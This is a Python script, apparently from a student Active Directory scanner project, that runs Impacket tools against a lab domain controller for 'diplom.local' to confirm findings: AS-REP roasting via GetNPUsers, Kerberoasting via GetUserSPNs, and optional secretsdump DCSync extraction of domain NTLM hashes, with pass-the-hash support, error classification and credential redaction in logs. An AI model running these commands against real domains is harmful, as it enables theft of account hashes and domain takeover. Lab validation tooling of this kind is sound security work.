#!/usr/bin/env python3
"""Локальный верификатор находок для стенда diplom.local (запускается вручную)."""

from __future__ import annotations

import argparse
import json
import re
import shutil
import subprocess
from datetime import datetime, timezone
from pathlib import Path
from typing import Any


AUTH_ERROR_PATTERNS: tuple[tuple[str, re.Pattern[str]], ...] = (
    ("STATUS_LOGON_FAILURE", re.compile(r"STATUS_LOGON_FAILURE|0xc000006d", re.IGNORECASE)),
    ("LOGON_TYPE_NOT_GRANTED", re.compile(r"STATUS_LOGON_TYPE_NOT_GRANTED|0xc000006e", re.IGNORECASE)),
    ("ACCOUNT_LOCKED_OUT", re.compile(r"STATUS_ACCOUNT_LOCKED_OUT|0xc0000234", re.IGNORECASE)),
    ("PASSWORD_EXPIRED", re.compile(r"STATUS_PASSWORD_EXPIRED|0xc0000071", re.IGNORECASE)),
    ("KRB_PREAUTH_FAILED", re.compile(r"KDC_ERR_PREAUTH_FAILED|PREAUTH_FAILED", re.IGNORECASE)),
    ("KRB_CLIENT_NOT_FOUND", re.compile(r"KDC_ERR_C_PRINCIPAL_UNKNOWN|C_PRINCIPAL_UNKNOWN", re.IGNORECASE)),
)

PRIVILEGE_ERROR_PATTERNS: tuple[tuple[str, re.Pattern[str]], ...] = (
    ("STATUS_ACCESS_DENIED", re.compile(r"STATUS_ACCESS_DENIED|0xc0000022|access is denied", re.IGNORECASE)),
    ("DRSUAPI_REPLICATION_DENIED", re.compile(r"DS-Replication-Get-Changes|DRS.*denied|GetNCChanges", re.IGNORECASE)),
    ("RPC_ACCESS_DENIED", re.compile(r"rpc_s_access_denied|nca_s_fault_access_denied", re.IGNORECASE)),
    ("SMB_STATUS_MORE_PROCESSING", re.compile(r"STATUS_LOGON_SERVER_FAILURE|0xc000005e", re.IGNORECASE)),
    ("ERROR_DS_DRA_BAD_DN", re.compile(r"ERROR_DS_DRA_BAD_DN|0x20f7", re.IGNORECASE)),
)

CLI_ERROR_PATTERNS: tuple[tuple[str, re.Pattern[str]], ...] = (
    ("UNRECOGNIZED_ARGUMENTS", re.compile(r"unrecognized arguments:", re.IGNORECASE)),
    ("INVALID_USAGE", re.compile(r"^usage:\s+|error:\s+the following arguments are required", re.IGNORECASE | re.MULTILINE)),
)


def _extract_error_snippet(combined_output: str) -> str:
    for line in combined_output.splitlines():
        s = line.strip()
        if not s:
            continue
        if any(
            token in s
            for token in (
                "ERROR:",
                "error:",
                "[-]",
                "SessionError",
                "Exception",
                "STATUS_",
                "0xc000",
                "KDC_ERR_",
            )
        ):
            return s[:300]
    lines = [ln.strip() for ln in combined_output.splitlines() if ln.strip()]
    return lines[-1][:300] if lines else ""


def classify_impacket_result(returncode: int | None, stdout: str, stderr: str) -> dict[str, Any]:
    """Классифицирует результат Impacket с учётом stdout/stderr, а не только returncode."""
    combined = f"{stdout}\n{stderr}".strip()
    snippet = _extract_error_snippet(combined)

    if returncode is None:
        return {
            "status": "error",
            "category": "execution_error",
            "code": "TIMEOUT_OR_OS_ERROR",
            "detail": snippet or "Process did not complete normally",
        }

    for code, pattern in CLI_ERROR_PATTERNS:
        if pattern.search(combined):
            return {
                "status": "error",
                "category": "cli_error",
                "code": code,
                "detail": snippet or code,
            }

    for code, pattern in AUTH_ERROR_PATTERNS:
        if pattern.search(combined):
            return {
                "status": "error",
                "category": "auth_error",
                "code": code,
                "detail": snippet or code,
            }

    for code, pattern in PRIVILEGE_ERROR_PATTERNS:
        if pattern.search(combined):
            return {
                "status": "error",
                "category": "privilege_error",
                "code": code,
                "detail": snippet or code,
            }

    if "RemoteOperations failed" in combined or "SessionError:" in combined:
        return {
            "status": "error",
            "category": "transport_or_auth_error",
            "code": "SMB_OR_RPC_FAILURE",
            "detail": snippet or "RemoteOperations failed",
        }

    if returncode != 0:
        return {
            "status": "error",
            "category": "execution_error",
            "code": f"EXIT_{returncode}",
            "detail": snippet or f"Non-zero exit code: {returncode}",
        }

    return {
        "status": "ok",
        "category": "ok",
        "code": "OK",
        "detail": "",
    }


def _redact_cmd(cmd: list[str], password: str, hashes: str) -> list[str]:
    redacted: list[str] = []
    skip_next = False
    for part in cmd:
        if skip_next:
            redacted.append("<REDACTED_HASHES>")
            skip_next = False
            continue
        if part == "-hashes":
            redacted.append(part)
            skip_next = True
            continue
        item = part
        if password and f":{password}" in item:
            item = item.replace(f":{password}", ":<REDACTED>")
        if hashes and hashes in item:
            item = item.replace(hashes, "<REDACTED_HASHES>")
        redacted.append(item)
    return redacted


def run_cmd(
    tool: str,
    cmd: list[str],
    out_file: Path,
    password: str = "",
    hashes: str = "",
    timeout: int = 120,
) -> dict[str, Any]:
    binary = shutil.which(cmd[0])
    redacted_cmd = _redact_cmd(cmd, password, hashes)
    if not binary:
        return {
            "tool": tool,
            "binary": cmd[0],
            "command": redacted_cmd,
            "returncode": None,
            "status": "error",
            "category": "cli_error",
            "code": "BINARY_NOT_FOUND",
            "detail": f"Executable not found in PATH: {cmd[0]}",
            "output_file": None,
        }

    try:
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        stdout = proc.stdout or ""
        stderr = proc.stderr or ""
        returncode: int | None = proc.returncode
    except subprocess.TimeoutExpired as exc:
        stdout = (exc.stdout or "") if isinstance(exc.stdout, str) else ""
        stderr = (exc.stderr or "") if isinstance(exc.stderr, str) else ""
        stderr = f"{stderr}\nTIMEOUT: exceeded {timeout}s".strip()
        returncode = None
    except OSError as exc:
        stdout = ""
        stderr = f"OSError: {exc}"
        returncode = None

    content = stdout
    if stderr:
        content = f"{content}\nSTDERR:\n{stderr}" if content else f"STDERR:\n{stderr}"
    out_file.write_text(content, encoding="utf-8")

    classification = classify_impacket_result(returncode, stdout, stderr)
    return {
        "tool": tool,
        "binary": cmd[0],
        "command": redacted_cmd,
        "returncode": returncode,
        "status": classification["status"],
        "category": classification["category"],
        "code": classification["code"],
        "detail": classification["detail"],
        "output_file": str(out_file),
    }


def _build_commands(args: argparse.Namespace) -> list[tuple[str, list[str], str]]:
    target = f"{args.domain}/{args.user}"
    has_hashes = bool(args.hashes.strip())
    has_password = bool(args.password)

    # 1. GetNPUsers (AS-REP Roasting check)
    if has_hashes:
        np_cmd = [
            "impacket-GetNPUsers",
            "-dc-ip",
            args.dc_ip,
            "-hashes",
            args.hashes.strip(),
            "-request",
            target,
        ]
    elif has_password:
        np_cmd = [
            "impacket-GetNPUsers",
            "-dc-ip",
            args.dc_ip,
            "-request",
            f"{target}:{args.password}",
        ]
    else:
        np_cmd = [
            "impacket-GetNPUsers",
            "-dc-ip",
            args.dc_ip,
            "-no-pass",
            "-request",
            target,
        ]

    # 2. GetUserSPNs (Kerberoasting check; фиксируем дублирующий target)
    if has_hashes:
        spn_cmd = [
            "impacket-GetUserSPNs",
            "-dc-ip",
            args.dc_ip,
            "-hashes",
            args.hashes.strip(),
            "-request",
            target,
        ]
    elif has_password:
        spn_cmd = [
            "impacket-GetUserSPNs",
            "-dc-ip",
            args.dc_ip,
            "-request",
            f"{target}:{args.password}",
        ]
    else:
        spn_cmd = [
            "impacket-GetUserSPNs",
            "-dc-ip",
            args.dc_ip,
            "-no-pass",
            "-request",
            target,
        ]

    commands: list[tuple[str, list[str], str]] = [
        ("impacket-GetNPUsers", np_cmd, "getnpusers"),
        ("impacket-GetUserSPNs", spn_cmd, "getuserspns"),
    ]

    # 3. secretsdump (опционально, требует валидных учётных данных и прав DRSUAPI/SMB)
    if args.include_secretsdump:
        sd_target = f"{target}@{args.dc_ip}"
        if has_hashes:
            sd_cmd = [
                "impacket-secretsdump",
                "-just-dc-ntlm",
                "-hashes",
                args.hashes.strip(),
                sd_target,
            ]
        elif has_password:
            sd_cmd = [
                "impacket-secretsdump",
                "-just-dc-ntlm",
                f"{target}:{args.password}@{args.dc_ip}",
            ]
        else:
            sd_cmd = [
                "impacket-secretsdump",
                "-just-dc-ntlm",
                "-no-pass",
                sd_target,
            ]
        commands.append(("impacket-secretsdump", sd_cmd, "secretsdump"))

    return commands


def main() -> None:
    parser = argparse.ArgumentParser(description="Lab proof runner for adScan")
    parser.add_argument("--dc-ip", default="192.168.10.10")
    parser.add_argument("--domain", default="diplom.local")
    parser.add_argument("--user", required=True)
    parser.add_argument("--password", default="")
    parser.add_argument("--hashes", default="", help="LM:NT for lab secretsdump")
    parser.add_argument("--include-secretsdump", action="store_true")
    parser.add_argument("--timeout", type=int, default=120)
    parser.add_argument("--out-dir", default="artifacts/lab_proof")
    args = parser.parse_args()

    out_dir = Path(args.out_dir)
    out_dir.mkdir(parents=True, exist_ok=True)
    ts = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")

    checks: list[dict[str, Any]] = []
    for tool_name, cmd, prefix in _build_commands(args):
        out_file = out_dir / f"{prefix}_{ts}.txt"
        checks.append(
            run_cmd(
                tool=tool_name,
                cmd=cmd,
                out_file=out_file,
                password=args.password,
                hashes=args.hashes,
                timeout=args.timeout,
            )
        )

    summary = {
        "generated_at": datetime.now(timezone.utc).isoformat(),
        "domain": args.domain,
        "dc_ip": args.dc_ip,
        "user": args.user,
        "auth_mode": "hashes" if args.hashes.strip() else ("password" if args.password else "no_pass"),
        "checks": checks,
    }
    summary_path = out_dir / "proof_summary.json"
    summary_path.write_text(json.dumps(summary, ensure_ascii=False, indent=2), encoding="utf-8")
    print(f"Saved summary: {summary_path}")


if __name__ == "__main__":
    main()
